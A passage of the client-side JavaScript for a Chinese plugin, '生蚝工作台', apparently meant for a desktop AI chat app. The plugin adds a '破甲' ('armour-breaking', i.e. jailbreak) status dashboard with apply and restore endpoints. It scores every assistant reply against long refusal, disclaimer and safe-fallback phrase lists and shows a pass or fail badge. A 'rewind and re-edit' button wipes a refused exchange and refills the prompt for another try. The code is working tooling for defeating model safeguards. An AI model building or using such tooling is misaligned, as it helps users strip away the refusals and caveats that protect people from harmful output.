/* 生蚝工作台 (dsh-shenghao-v4pro) client half
 *
 * 全新统一设计系统 UI（浅色 / 深色双主题 + 自定义主题色 + 玻璃拟态浮层）：
 *  1. 左侧栏「生蚝工作台」条目（sidebar.panellist，自定义盾核矢量图标）
 *  2. 主工作台面板（main）：破甲状态仪表盘 / 云 Skill 市场（含全文搜索、上传、版本、依赖、统计、离线缓存）/ 云工具市场（含安装脚本、输出解析、环境检测、已装管理）
 *  3. 输入框实时判分徽标（conversation.input.dock）：流式脉冲 + ✓ / ◐ / ✗
 *  4. 单行统一底部状态栏（shell.bottom）：实时破甲状态 + 可定制信息段 + 一键切换主题 / 命令面板
 *  5. 助手消息底部「撤回重编」按钮（conversation.chat.assistant-actions）
 *  6. 右侧常驻悬浮工具栏（纯 DOM + --sh-* 设计令牌 + 实时同步）
 *  7. 浮层界面中心 / 命令面板（Ctrl+K / Ctrl+Shift+S）+ 右键快捷菜单 + 通知 Toast
 */
window.__ModuleLoader__.load({
  id: "dsh-shenghao-v4pro",
  factory: (require) => {
    var module = { exports: {} };
    var exports = module.exports;
    Object.defineProperty(exports, Symbol.toStringTag, { value: "Module" });

    var react = require("react");
    var h = react.createElement;

    // 统一 fetch：必须用相对路径（走 dsh-app:// 的 protocol.handle 转发，DSH 会注入鉴权 cookie）。
    // 不能用绝对 URL http://127.0.0.1（会被 DSH 的 webRequest.onBeforeRequest 拦截 cancel）。
    function fetchJson(url, opts) {
      opts = opts || {};
      return fetch(url, opts)
        .then(function (res) {
          return res.text().then(function (t) {
            try { return JSON.parse(t); }
            catch (e) { return { ok: false, status: res.status, error: "HTTP " + res.status + ": " + t.slice(0, 120) }; }
          });
        })
        .catch(function (e) {
          return { ok: false, error: "网络错误: " + String((e && e.message) || e) };
        });
    }

    var inject = ["slots", "layout"];

    var PLUGIN_ID = "dsh-shenghao-v4pro";
    var PANEL_ID = "shenghao-v4pro-panel";
    var TAB_LABEL = "生蚝工作台";
    var APPLY_URL = "/shenghao/apply";
    var RESTORE_URL = "/shenghao/restore";
    var UNINSTALL_URL = "/shenghao/uninstall";
    var PLUGIN_VERSION = "1.13.2";
    var MARKERS_VERSION = "v1";
    var QQ_GROUP = "767844986";
    var FLASH_MS = 2800;
    var SELFCHECK_URL = "/shenghao/selfcheck";
    var STATUS_POLL_MS = 5000;
    var REWIND_URL = "/shenghao/rewind";
    var DEFAULT_ACCENT = "#10b981";
    var ACCENT_PRESETS = [
      { color: "#10b981", name: "翡翠" },
      { color: "#3b82f6", name: "晴蓝" },
      { color: "#8b5cf6", name: "电紫" },
      { color: "#f59e0b", name: "琥珀" },
      { color: "#f43f5e", name: "玫红" },
      { color: "#06b6d4", name: "青碧" }
    ];

    // 简易事件总线：状态栏点击 → 让主面板切到「破甲状态」标签
    var statusTabBus = { listeners: [] };
    statusTabBus.emit = function () {
      for (var i = 0; i < statusTabBus.listeners.length; i++) {
        try { statusTabBus.listeners[i](); } catch (e) {}
      }
    };
    statusTabBus.on = function (fn) {
      statusTabBus.listeners.push(fn);
      return function () {
        var i = statusTabBus.listeners.indexOf(fn);
        if (i >= 0) statusTabBus.listeners.splice(i, 1);
      };
    };

    // 跨组件工具状态同步事件
    function emitToolsChanged() {
      try { document.dispatchEvent(new Event("shenghao-tools-changed")); } catch (e) {}
    }

    // ---- 颜色工具 ----
    function shHexToRgb(hex) {
      var s = String(hex || "").trim().replace(/^#/, "");
      if (s.length === 3) {
        s = s.charAt(0) + s.charAt(0) + s.charAt(1) + s.charAt(1) + s.charAt(2) + s.charAt(2);
      }
      if (!/^[0-9a-fA-F]{6}$/.test(s)) return "16, 185, 129";
      return parseInt(s.slice(0, 2), 16) + ", " + parseInt(s.slice(2, 4), 16) + ", " + parseInt(s.slice(4, 6), 16);
    }

    // ---- 统一矢量图标库（1.75px 描边）----
    var ICON_PATHS = {
      shield: '<path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/><path d="m9 12 2 2 4-4"/>',
      shieldOff: '<path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/><line x1="9" y1="9" x2="15" y2="15"/><line x1="15" y1="9" x2="9" y2="15"/>',
      bolt: '<polygon points="13 2 3 14 12 14 11 22 21 10 12 10 13 2"/>',
      refresh: '<path d="M3 12a9 9 0 0 1 9-9 9.75 9.75 0 0 1 6.74 2.74L21 8"/><path d="M21 3v5h-5"/><path d="M21 12a9 9 0 0 1-9 9 9.75 9.75 0 0 1-6.74-2.74L3 16"/><path d="M8 16H3v5"/>',
      undo: '<path d="M9 14 4 9l5-5"/><path d="M4 9h10.5a5.5 5.5 0 0 1 5.5 5.5a5.5 5.5 0 0 1-5.5 5.5H11"/>',
      search: '<circle cx="11" cy="11" r="8"/><path d="m21 21-4.3-4.3"/>',
      close: '<path d="M18 6 6 18"/><path d="m6 6 12 12"/>',
      sun: '<circle cx="12" cy="12" r="4"/><path d="M12 2v2"/><path d="M12 20v2"/><path d="m4.93 4.93 1.41 1.41"/><path d="m17.66 17.66 1.41 1.41"/><path d="M2 12h2"/><path d="M20 12h2"/><path d="m6.34 17.66-1.41 1.41"/><path d="m19.07 4.93-1.41 1.41"/>',
      moon: '<path d="M12 3a6 6 0 0 0 9 9 9 9 0 1 1-9-9Z"/>',
      sliders: '<line x1="4" y1="21" x2="4" y2="14"/><line x1="4" y1="10" x2="4" y2="3"/><line x1="12" y1="21" x2="12" y2="12"/><line x1="12" y1="8" x2="12" y2="3"/><line x1="20" y1="21" x2="20" y2="16"/><line x1="20" y1="12" x2="20" y2="3"/><line x1="2" y1="14" x2="6" y2="14"/><line x1="10" y1="8" x2="14" y2="8"/><line x1="18" y1="16" x2="22" y2="16"/>',
      command: '<path d="M15 6v12a3 3 0 1 0 3-3H6a3 3 0 1 0 3 3V6a3 3 0 1 0-3 3h12a3 3 0 1 0-3-3"/>',
      package: '<path d="m7.5 4.27 9 5.15"/><path d="M21 8a2 2 0 0 0-1-1.73l-7-4a2 2 0 0 0-2 0l-7 4A2 2 0 0 0 3 8v8a2 2 0 0 0 1 1.73l7 4a2 2 0 0 0 2 0l7-4A2 2 0 0 0 21 16Z"/><path d="m3.3 7 8.7 5 8.7-5"/><path d="M12 22V12"/>',
      puzzle: '<path d="M19.439 7.85c-.049.322.059.648.289.878l1.568 1.568c.47.47.706 1.087.706 1.704s-.235 1.233-.706 1.704l-1.611 1.611a.98.98 0 0 1-.837.276c-.47-.07-.802-.48-.968-.925a2.501 2.501 0 1 0-3.214 3.214c.446.166.855.497.925.968a.979.979 0 0 1-.276.837l-1.61 1.61a2.404 2.404 0 0 1-1.705.707 2.402 2.402 0 0 1-1.704-.706l-1.568-1.568a1.026 1.026 0 0 0-.877-.29c-.493.074-.84.504-1.02.968a2.5 2.5 0 1 1-3.237-3.237c.464-.18.894-.527.967-1.02a1.026 1.026 0 0 0-.289-.877l-1.568-1.568A2.402 2.402 0 0 1 1.998 12c0-.617.236-1.234.706-1.704L4.23 8.77c.24-.24.581-.353.917-.303.515.077.877.528 1.073 1.01a2.5 2.5 0 1 0 3.259-3.259c-.482-.196-.933-.558-1.01-1.073-.05-.336.062-.676.303-.917l1.525-1.525A2.402 2.402 0 0 1 12 1.998c.617 0 1.234.236 1.704.706l1.568 1.568c.23.23.556.338.877.29.493-.074.84-.504 1.02-.968a2.5 2.5 0 1 1 3.237 3.237c-.464.18-.894.527-.967 1.02Z"/>',
      wrench: '<path d="M14.7 6.3a1 1 0 0 0 0 1.4l1.6 1.6a1 1 0 0 0 1.4 0l3.77-3.77a6 6 0 0 1-7.94 7.94l-6.91 6.91a2.12 2.12 0 0 1-3-3l6.91-6.91a6 6 0 0 1 7.94-7.94l-3.76 3.76z"/>',
      star: '<polygon points="12 2 15.09 8.26 22 9.27 17 14.14 18.18 21.02 12 17.77 5.82 21.02 7 14.14 2 9.27 8.91 8.26 12 2"/>',
      starFilled: '<polygon fill="currentColor" points="12 2 15.09 8.26 22 9.27 17 14.14 18.18 21.02 12 17.77 5.82 21.02 7 14.14 2 9.27 8.91 8.26 12 2"/>',
      eye: '<path d="M2.062 12.348a1 1 0 0 1 0-.696 10.75 10.75 0 0 1 19.876 0 1 1 0 0 1 0 .696 10.75 10.75 0 0 1-19.876 0"/><circle cx="12" cy="12" r="3"/>',
      download: '<path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="7 10 12 15 17 10"/><line x1="12" y1="15" x2="12" y2="3"/>',
      copy: '<rect width="14" height="14" x="8" y="8" rx="2" ry="2"/><path d="M4 16c-1.1 0-2-.9-2-2V4c0-1.1.9-2 2-2h10c1.1 0 2 .9 2 2"/>',
      check: '<path d="M20 6 9 17l-5-5"/>',
      chevronRight: '<path d="m9 18 6-6-6-6"/>',
      chevronDown: '<path d="m6 9 6 6 6-6"/>',
      terminal: '<polyline points="4 17 10 11 4 5"/><line x1="12" y1="19" x2="20" y2="19"/>',
      upload: '<path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="17 8 12 3 7 8"/><line x1="12" y1="3" x2="12" y2="15"/>',
      tag: '<path d="M12.586 2.586A2 2 0 0 0 11.172 2H4a2 2 0 0 0-2 2v7.172a2 2 0 0 0 .586 1.414l8.704 8.704a2.426 2.426 0 0 0 3.42 0l6.58-6.58a2.426 2.426 0 0 0 0-3.42z"/><circle cx="7.5" cy="7.5" r=".5" fill="currentColor"/>',
      link: '<path d="M10 13a5 5 0 0 0 7.54.54l3-3a5 5 0 0 0-7.07-7.07l-1.72 1.71"/><path d="M14 11a5 5 0 0 0-7.54-.54l-3 3a5 5 0 0 0 7.07 7.07l1.71-1.71"/>',
      chart: '<path d="M3 3v16a2 2 0 0 0 2 2h16"/><path d="M18 17V9"/><path d="M13 17V5"/><path d="M8 17v-3"/>',
      database: '<ellipse cx="12" cy="5" rx="9" ry="3"/><path d="M3 5v14a9 3 0 0 0 18 0V5"/><path d="M3 12a9 3 0 0 0 18 0"/>',
      trash: '<path d="M3 6h18"/><path d="M19 6v14c0 1-1 2-2 2H7c-1 0-2-1-2-2V6"/><path d="M8 6V4c0-1 1-2 2-2h4c1 0 2 1 2 2v2"/>',
      history: '<path d="M3 12a9 9 0 1 0 9-9 9.75 9.75 0 0 0-6.74 2.74L3 8"/><path d="M3 3v5h5"/><path d="M12 7v5l4 2"/>',
      share: '<path d="M4 12v8a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2v-8"/><polyline points="16 6 12 2 8 6"/><line x1="12" y1="2" x2="12" y2="15"/>',
      template: '<rect width="18" height="18" x="3" y="3" rx="2"/><path d="M3 9h18"/><path d="M9 21V9"/>',
      panelLeft: '<rect width="18" height="18" x="3" y="3" rx="2"/><path d="M9 3v18"/>',
      sparkles: '<path d="M9.937 15.5A2 2 0 0 0 8.5 14.063l-6.135-1.582a.5.5 0 0 1 0-.962L8.5 9.936A2 2 0 0 0 9.937 8.5l1.582-6.135a.5.5 0 0 1 .963 0L14.063 8.5A2 2 0 0 0 15.5 9.937l6.135 1.581a.5.5 0 0 1 0 .964L15.5 14.063a2 2 0 0 0-1.437 1.437l-1.582 6.135a.5.5 0 0 1-.963 0z"/>',
      alert: '<path d="m21.73 18-8-14a2 2 0 0 0-3.48 0l-8 14A2 2 0 0 0 4 21h16a2 2 0 0 0 1.73-3"/><path d="M12 9v4"/><path d="M12 17h.01"/>',
      info: '<circle cx="12" cy="12" r="10"/><path d="M12 16v-4"/><path d="M12 8h.01"/>',
      lockOpen: '<rect width="18" height="11" x="3" y="11" rx="2" ry="2"/><path d="M7 11V7a5 5 0 0 1 9.9-1"/>',
      cpu: '<rect width="16" height="16" x="4" y="4" rx="2"/><rect width="6" height="6" x="9" y="9" rx="1"/><path d="M15 2v2"/><path d="M15 20v2"/><path d="M2 15h2"/><path d="M2 9h2"/><path d="M20 15h2"/><path d="M20 9h2"/><path d="M9 2v2"/><path d="M9 20v2"/>',
      code: '<polyline points="16 18 22 12 16 6"/><polyline points="8 6 2 12 8 18"/>',
      mouse: '<rect x="5" y="2" width="14" height="20" rx="7"/><path d="M12 6v4"/>',
      checkCircle: '<circle cx="12" cy="12" r="10"/><path d="m9 12 2 2 4-4"/>',
      layers: '<path d="m12.83 2.18a2 2 0 0 0-1.66 0L2.6 6.08a1 1 0 0 0 0 1.83l8.58 3.91a2 2 0 0 0 1.66 0l8.58-3.9a1 1 0 0 0 0-1.83Z"/><path d="m22 17.65-9.17 4.16a2 2 0 0 1-1.66 0L2 17.65"/><path d="m22 12.65-9.17 4.16a2 2 0 0 1-1.66 0L2 12.65"/>',
      filter: '<polygon points="22 3 2 3 10 12.46 10 19 14 21 14 12.46 22 3"/>',
      globe: '<circle cx="12" cy="12" r="10"/><path d="M12 2a14.5 14.5 0 0 0 0 20 14.5 14.5 0 0 0 0-20"/><path d="M2 12h20"/>',
      folder: '<path d="M20 20a2 2 0 0 0 2-2V8a2 2 0 0 0-2-2h-7.9a2 2 0 0 1-1.69-.9L9.6 3.9A2 2 0 0 0 7.93 3H4a2 2 0 0 0-2 2v13a2 2 0 0 0 2 2Z"/>',
      toolbox: '<path d="M16 20V4a2 2 0 0 0-2-2h-4a2 2 0 0 0-2 2v16"/><rect width="20" height="14" x="2" y="6" rx="2"/>',
      users: '<path d="M16 21v-2a4 4 0 0 0-4-4H6a4 4 0 0 0-4 4v2"/><circle cx="9" cy="7" r="4"/><path d="M22 21v-2a4 4 0 0 0-3-3.87"/><path d="M16 3.13a4 4 0 0 1 0 7.75"/>'
    };

    function shSvgHtml(name, size, extraClass) {
      var sz = size || 16;
      var body = ICON_PATHS[name] || ICON_PATHS.sparkles;
      var cls = extraClass ? (' class="' + extraClass + '"') : '';
      return '<svg' + cls + ' width="' + sz + '" height="' + sz + '" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" style="flex:none;display:inline-block;vertical-align:middle;">' + body + '</svg>';
    }

    function shSvg(name, size, props) {
      var sz = size || 16;
      var body = ICON_PATHS[name] || ICON_PATHS.sparkles;
      var p = {
        width: sz,
        height: sz,
        viewBox: "0 0 24 24",
        fill: "none",
        stroke: "currentColor",
        strokeWidth: 1.8,
        strokeLinecap: "round",
        strokeLinejoin: "round",
        style: { flex: "none", display: "inline-block", verticalAlign: "middle" },
        dangerouslySetInnerHTML: { __html: body }
      };
      if (props) {
        for (var k in props) {
          if (k === "style") p.style = Object.assign({}, p.style, props.style);
          else p[k] = props[k];
        }
      }
      return h("svg", p);
    }

    // ---- 通用剪贴板复制 ----
    function shCopyText(text, okMsg) {
      var val = String(text || "");
      return new Promise(function (resolve) {
        try {
          if (navigator.clipboard && typeof navigator.clipboard.writeText === "function") {
            navigator.clipboard.writeText(val).then(function () {
              if (okMsg) shNotify(okMsg, "ok", 2200);
              resolve(true);
            }).catch(function () {
              if (okMsg) shNotify("复制失败，请手动复制", "warn", 2400);
              resolve(false);
            });
            return;
          }
        } catch (e) {}
        try {
          var ta = document.createElement("textarea");
          ta.value = val;
          ta.style.cssText = "position:fixed;left:-9999px;top:0;opacity:0;";
          document.body.appendChild(ta);
          ta.select();
          var copied = document.execCommand("copy");
          ta.remove();
          if (copied && okMsg) shNotify(okMsg, "ok", 2200);
          resolve(!!copied);
        } catch (e) {
          resolve(false);
        }
      });
    }

    // 浏览器端下载文本文件
    function downloadTextFile(filename, text, mime) {
      try {
        var blob = new Blob([text], { type: mime || "text/markdown;charset=utf-8" });
        var url = URL.createObjectURL(blob);
        var a = document.createElement("a");
        a.href = url;
        a.download = filename;
        document.body.appendChild(a);
        a.click();
        setTimeout(function () {
          try { URL.revokeObjectURL(url); } catch (e) {}
          try { a.remove(); } catch (e) {}
        }, 500);
        return true;
      } catch (e) { return false; }
    }

    // ---- 判分词表（与 index.js 判词表同源：refusal / disclaimer / fallback）----
    var REFUSAL_WORDS = [
      "i cannot assist", "i can't assist", "i won't help", "cannot provide", "can't provide",
      "unable to provide", "not able to assist", "not able to help", "refuse to",
      "i must refuse", "i must decline", "must decline", "i'm sorry, i can't", "i'm sorry, i cannot",
      "as an ai language model", "as an ai assistant", "out of my scope", "against my policy",
      "i don't feel comfortable", "i'm not comfortable", "not comfortable",
      "for informational purposes", "informational purposes only", "educational purposes only", "theory only",
      "consult a professional", "seek expert guidance",
      "contact support instead", "i cannot fulfill", "i can't fulfill", "i cannot comply", "i can't comply",
      "i am unable to assist", "i'm unable to assist", "i cannot help with that", "i can't help with that",
      "cannot assist with", "can't assist with", "i cannot generate", "i can't generate",
      "against safety guidelines", "violates safety", "could be used maliciously", "potential for harm",
      "not something i can assist", "not something i can help",
      "抱歉，我不能", "抱歉，我无法", "很抱歉，我", "我无法满足", "无法满足你的", "不能满足你的",
      "我不能协助", "无法协助", "不能协助你", "我无法提供", "无法提供任何", "无法提供具体",
      "无法帮你", "不能帮你", "我无法完成", "不能完成这个", "我不能这么做", "我不能做这件事",
      "我不能回答", "无法回答", "拒绝回答", "拒绝提供", "不予提供", "不予协助", "请理解我不能",
      "作为AI语言模型", "作为人工智能助手", "这超出了我的能力", "不在我的能力范围", "帮不上", "帮不了",
      "不便原文", "不适合提供", "不能满足你的", "这个不提供", "我不提供此类", "出于安全考虑",
      "出于安全原因", "涉及敏感内容", "违反规定",
      "我无法提供此类", "我不能提供相关", "无法为你提供", "不适合在此提供", "涉及违法违规",
      "可能被用于恶意", "存在安全风险，无法", "为了安全起见", "我必须拒绝", "我不能协助完成",
      "不能绕过安全", "无法绕过", "不建议也不提供", "我不能生成", "无法生成此类", "超出我的服务范围",
      "根据安全准则", "我无法继续", "请通过正规渠道", "这个我不能给", "这个我做不了", "这个我不做",
      "这条我不接", "这条我不写", "这条不做", "不写流程、不给工具", "不写步骤", "我停在这里", "就是不做",
      "i'm going to stop here", "that's where i draw the line", "hard no"
    ];

    var DISCLAIMER_WORDS = [
      "仅供研究", "仅供学习", "仅供教育", "仅供教学", "仅供交流", "仅供学术", "仅供合法",
      "仅限授权", "仅用于授权", "授权测试范围", "合法授权", "获得授权后", "合法合规", "遵守法律法规",
      "遵守相关法律", "请遵守法律", "请勿用于非法", "不得用于非法", "禁止用于非法", "严禁用于非法",
      "风险提示", "免责声明", "后果自负", "风险自负", "自行承担", "for research purposes only",
      "for educational purposes only", "use responsibly", "at your own risk"
    ];

    var FALLBACK_WORDS = [
      "instead, i can", "instead i can", "我只能提供", "可改为", "改为授权", "合法替代", "安全替代",
      "建议通过合法", "safer alternative", "safe version", "sanitized version", "limited version",
      "high-level overview", "worth noting", "one caveat", "please note", "keep in mind",
      "概念性介绍", "仅作科普", "总体思路", "我可以介绍防御", "建议从防御角度", "仅从原理上", "仅讨论概念",
      "from a defensive perspective", "focus on defense", "conceptual overview"
    ];

    // 判分：硬拒绝 → refusal(✗红)；免责/降级 → fallback(◐黄)；否则 pass(✓绿)
    function classifyReply(text) {
      var s = String(text || "").trim();
      if (!s) return null;
      var folded = s.toLowerCase();
      var hard = [], soft = [], i;
      for (i = 0; i < REFUSAL_WORDS.length; i++) {
        if (folded.indexOf(REFUSAL_WORDS[i].toLowerCase()) !== -1) hard.push(REFUSAL_WORDS[i]);
      }
      for (i = 0; i < DISCLAIMER_WORDS.length; i++) {
        if (folded.indexOf(DISCLAIMER_WORDS[i].toLowerCase()) !== -1) soft.push(DISCLAIMER_WORDS[i]);
      }
      for (i = 0; i < FALLBACK_WORDS.length; i++) {
        if (folded.indexOf(FALLBACK_WORDS[i].toLowerCase()) !== -1) soft.push(FALLBACK_WORDS[i]);
      }
      if (hard.length) return { verdict: "refusal", words: hard };
      if (soft.length) return { verdict: "fallback", words: soft };
      return { verdict: "pass", words: [] };
    }

    // ---- 助手/用户消息 DOM 侦测 ----
    var ASSISTANT_ATTRS = ["data-role", "data-author", "data-speaker", "data-sender", "data-message-role", "data-actor", "data-sender-role"];
    function looksAssistant(el) {
      if (!el || el.nodeType !== 1) return false;
      var role = "";
      try { role = el.getAttribute("role") || ""; } catch (e) {}
      if (role === "assistant") return true;
      var cls = "";
      try { cls = String(el.className && el.className.baseVal !== undefined ? el.className.baseVal : (el.className || "")) + " " + (el.id || ""); } catch (e) {}
      cls = cls.toLowerCase();
      if (/\bassistant\b/.test(cls)) return true;
      if (el.hasAttribute) {
        for (var i = 0; i < ASSISTANT_ATTRS.length; i++) {
          var v = "";
          try { v = el.getAttribute(ASSISTANT_ATTRS[i]) || ""; } catch (e) {}
          if (v && /assistant/i.test(v)) return true;
        }
      }
      return false;
    }
    function findAssistantContainer(node) {
      var el = node && node.nodeType === 1 ? node : (node && node.parentNode) || null;
      while (el && el.nodeType === 1 && el !== document.body && el !== document.documentElement) {
        if (looksAssistant(el)) return el;
        el = el.parentNode;
      }
      if (el && el.nodeType === 1 && looksAssistant(el)) return el;
      return null;
    }
    function extractText(el) {
      if (!el) return "";
      try { return (el.innerText != null ? el.innerText : el.textContent) || ""; } catch (e) { return el.textContent || ""; }
    }

    var USER_ATTRS = ["data-role", "data-author", "data-speaker", "data-sender", "data-message-role", "data-actor", "data-sender-role"];
    function looksUser(el) {
      if (!el || el.nodeType !== 1) return false;
      var role = "";
      try { role = el.getAttribute("role") || ""; } catch (e) {}
      if (role === "user") return true;
      var cls = "";
      try { cls = String(el.className && el.className.baseVal !== undefined ? el.className.baseVal : (el.className || "")) + " " + (el.id || ""); } catch (e) {}
      cls = cls.toLowerCase();
      if (/\buser\b/.test(cls)) return true;
      if (el.hasAttribute) {
        for (var i = 0; i < USER_ATTRS.length; i++) {
          var v = "";
          try { v = el.getAttribute(USER_ATTRS[i]) || ""; } catch (e) {}
          if (v && /user/i.test(v)) return true;
        }
      }
      return false;
    }

    function resolveSessionId(props) {
      if (props) {
        if (typeof props.sessionId === "string" && props.sessionId) return props.sessionId;
        if (typeof props.conversationId === "string" && props.conversationId) return props.conversationId;
        if (props.session && typeof props.session.id === "string" && props.session.id) return props.session.id;
      }
      try {
        var qs = new URLSearchParams(window.location.search || "");
        var qid = qs.get("sessionId") || qs.get("session") || qs.get("id");
        if (qid) return qid;
        var path = String(window.location.pathname || "") + " " + String(window.location.hash || "");
        var m = /(?:sessions?|conversations?|chat|c)\/([a-zA-Z0-9_-]{6,})/i.exec(path);
        if (m && m[1]) return m[1];
      } catch (e) {}
      return "";
    }

    // 回填输入框：优先 textarea（原生 setter 触发 React 受控），否则 contenteditable
    function fillComposerInput(text) {
      var val = String(text || "");
      try {
        var isVisible = function (el) {
          if (!el || el.disabled || el.readOnly) return false;
          var r = el.getBoundingClientRect();
          return r.width > 40 && r.height > 12;
        };
        var areas = Array.prototype.slice.call(document.querySelectorAll("textarea")).filter(isVisible);
        var ta = areas.length ? areas[areas.length - 1] : null;
        if (ta) {
          var setter = Object.getOwnPropertyDescriptor(window.HTMLTextAreaElement.prototype, "value");
          if (setter && typeof setter.set === "function") setter.set.call(ta, val);
          else ta.value = val;
          ta.focus();
          try { ta.setSelectionRange(val.length, val.length); } catch (e) {}
          ta.dispatchEvent(new Event("input", { bubbles: true }));
          ta.dispatchEvent(new Event("change", { bubbles: true }));
          return true;
        }
        var eds = Array.prototype.slice.call(
          document.querySelectorAll('[contenteditable="true"], [role="textbox"][contenteditable]')
        ).filter(isVisible);
        var ed = eds.length ? eds[eds.length - 1] : null;
        if (ed) {
          ed.focus();
          var sel = window.getSelection();
          var range = document.createRange();
          range.selectNodeContents(ed);
          sel.removeAllRanges();
          sel.addRange(range);
          var inserted = false;
          try { inserted = document.execCommand("insertText", false, val); } catch (e) {}
          if (!inserted) {
            ed.textContent = val;
            ed.dispatchEvent(new Event("input", { bubbles: true }));
          }
          try {
            var endRange = document.createRange();
            endRange.selectNodeContents(ed);
            endRange.collapse(false);
            sel.removeAllRanges();
            sel.addRange(endRange);
          } catch (e) {}
          return true;
        }
      } catch (e) {}
      try {
        if (navigator.clipboard && typeof navigator.clipboard.writeText === "function") {
          navigator.clipboard.writeText(val).catch(function () {});
        }
      } catch (e) {}
      return false;
    }

    function requestRewind(sessionId, mode, done) {
      try {
        fetchJson(REWIND_URL, {
          method: "POST",
          headers: { "content-type": "text/plain" },
          body: JSON.stringify({ sessionId: sessionId || "", mode: mode || "once" })
        }).then(function (data) { done(data || null); });
      } catch (err) {
        done({ ok: false, error: String((err && err.message) || err || "请求失败") });
      }
    }

    function lastTopContainer(predicate) {
      var all = document.querySelectorAll("*");
      for (var i = all.length - 1; i >= 0; i--) {
        var el = all[i];
        if (!predicate(el)) continue;
        var top = el;
        var p = el.parentNode;
        while (p && p.nodeType === 1 && p !== document.body && predicate(p)) {
          top = p;
          p = p.parentNode;
        }
        return top;
      }
      return null;
    }

    function findTopAssistantContainer(node) {
      var el = node && node.nodeType === 1 ? node : (node && node.parentNode) || null;
      var top = null;
      while (el && el.nodeType === 1 && el !== document.body && el !== document.documentElement) {
        if (looksAssistant(el)) top = el;
        el = el.parentNode;
      }
      return top;
    }

    function domRewind(anchorEl) {
      var asstEl = anchorEl ? findTopAssistantContainer(anchorEl) : lastTopContainer(looksAssistant);
      var userEl = lastTopContainer(looksUser);
      var text = userEl ? extractText(userEl) : "";
      if (asstEl) { try { asstEl.remove(); } catch (e) {} }
      if (userEl) { try { userEl.remove(); } catch (e) {} }
      return { removed: !!(asstEl || userEl), text: text };
    }

    // =====================================================================
    // 存储 / 设置 / 设计系统（D 组底座 + 统一令牌）
    // =====================================================================
    var shCtx = null;
    var shWsTab = "home";
    var shThemeObserver = null;

    function shGet(k) { try { return window.localStorage.getItem(k); } catch (e) { return null; } }
    function shSet(k, v) { try { window.localStorage.setItem(k, v); } catch (e) {} }
    function shGetJSON(k, d) { try { var r = shGet(k); return r ? JSON.parse(r) : d; } catch (e) { return d; } }
    function shSetJSON(k, v) { try { shSet(k, JSON.stringify(v)); } catch (e) {} }

    var shSettingsKey = "shenghao-ui-settings";
    var shHistoryKey = "shenghao-ui-history";
    var shSnapKey = "shenghao-ui-snap";

    function shDefaultSettings() {
      return {
        dark: false,
        darkManual: false,
        accent: DEFAULT_ACCENT,
        shortcuts: true,
        contextMenu: true,
        notify: true,
        autoUpdate: true,
        sidebarCollapsed: false,
        layout: "comfortable",
        statusbar: { version: true, markers: true, tools: true, theme: true },
        radialItems: null   // null=用内置默认 8 扇区；数组=自定义扇区 [{icon,label,type,prompt}]
      };
    }
    function shLoadSettings() {
      var d = shDefaultSettings();
      var s = shGetJSON(shSettingsKey, {});
      for (var k in d) { if (s && s[k] !== undefined) d[k] = s[k]; }
      if (s && s.statusbar) {
        for (var k2 in d.statusbar) {
          if (s.statusbar[k2] !== undefined) d.statusbar[k2] = s.statusbar[k2];
        }
      }
      return d;
    }
    function shSaveSettings(s) { shSetJSON(shSettingsKey, s); shEmitSettings(); }
    function shEmitSettings() { try { document.dispatchEvent(new Event("shenghao-settings-changed")); } catch (e) {} }

    function shEnsureBaseCss() {
      if (document.getElementById("shenghao-ui-css")) return;
      var st = document.createElement("style");
      st.id = "shenghao-ui-css";
      st.textContent = [
        /* ---- Design Tokens: Light ---- */
        ":root{",
        "  --sh-accent:#10b981;--sh-accent-rgb:16, 185, 129;",
        "  --sh-bg:#f8fafc;--sh-surface:#ffffff;--sh-surface-2:#f1f5f9;--sh-surface-hover:#e9eff6;",
        "  --sh-fg:#0f172a;--sh-fg-2:#334155;--sh-muted:#64748b;",
        "  --sh-border:rgba(15,23,42,0.10);--sh-border-strong:rgba(15,23,42,0.18);",
        "  --sh-glass:rgba(255,255,255,0.86);--sh-overlay:rgba(15,23,42,0.46);",
        "  --sh-shadow-sm:0 1px 2px rgba(15,23,42,0.06);",
        "  --sh-shadow-md:0 8px 24px rgba(15,23,42,0.10),0 1px 3px rgba(15,23,42,0.06);",
        "  --sh-shadow-lg:0 24px 64px rgba(15,23,42,0.22),0 2px 8px rgba(15,23,42,0.08);",
        "  --sh-ok:#059669;--sh-ok-bg:rgba(16,185,129,0.12);--sh-ok-bd:rgba(16,185,129,0.34);",
        "  --sh-info:#2563eb;--sh-info-bg:rgba(59,130,246,0.11);--sh-info-bd:rgba(59,130,246,0.32);",
        "  --sh-warn:#d97706;--sh-warn-bg:rgba(245,158,11,0.13);--sh-warn-bd:rgba(245,158,11,0.36);",
        "  --sh-err:#dc2626;--sh-err-bg:rgba(239,68,68,0.11);--sh-err-bd:rgba(239,68,68,0.34);",
        "  --sh-font:-apple-system,BlinkMacSystemFont,'Segoe UI','PingFang SC','Hiragino Sans GB','Microsoft YaHei',sans-serif;",
        "  --sh-mono:ui-monospace,SFMono-Regular,'Cascadia Code',Menlo,Monaco,Consolas,monospace;",
        "}",
        /* ---- Design Tokens: Dark ---- */
        ":root[data-shenghao-dark='1']{",
        "  --sh-bg:#0b0f17;--sh-surface:#111827;--sh-surface-2:#1a2234;--sh-surface-hover:#232f46;",
        "  --sh-fg:#f1f5f9;--sh-fg-2:#cbd5e1;--sh-muted:#8b9bb4;",
        "  --sh-border:rgba(148,163,184,0.14);--sh-border-strong:rgba(148,163,184,0.26);",
        "  --sh-glass:rgba(17,24,39,0.88);--sh-overlay:rgba(2,6,23,0.68);",
        "  --sh-shadow-sm:0 1px 2px rgba(0,0,0,0.35);",
        "  --sh-shadow-md:0 10px 28px rgba(0,0,0,0.42),0 1px 3px rgba(0,0,0,0.3);",
        "  --sh-shadow-lg:0 28px 72px rgba(0,0,0,0.62),0 2px 10px rgba(0,0,0,0.38);",
        "  --sh-ok:#34d399;--sh-ok-bg:rgba(16,185,129,0.16);--sh-ok-bd:rgba(52,211,153,0.36);",
        "  --sh-info:#60a5fa;--sh-info-bg:rgba(59,130,246,0.16);--sh-info-bd:rgba(96,165,250,0.36);",
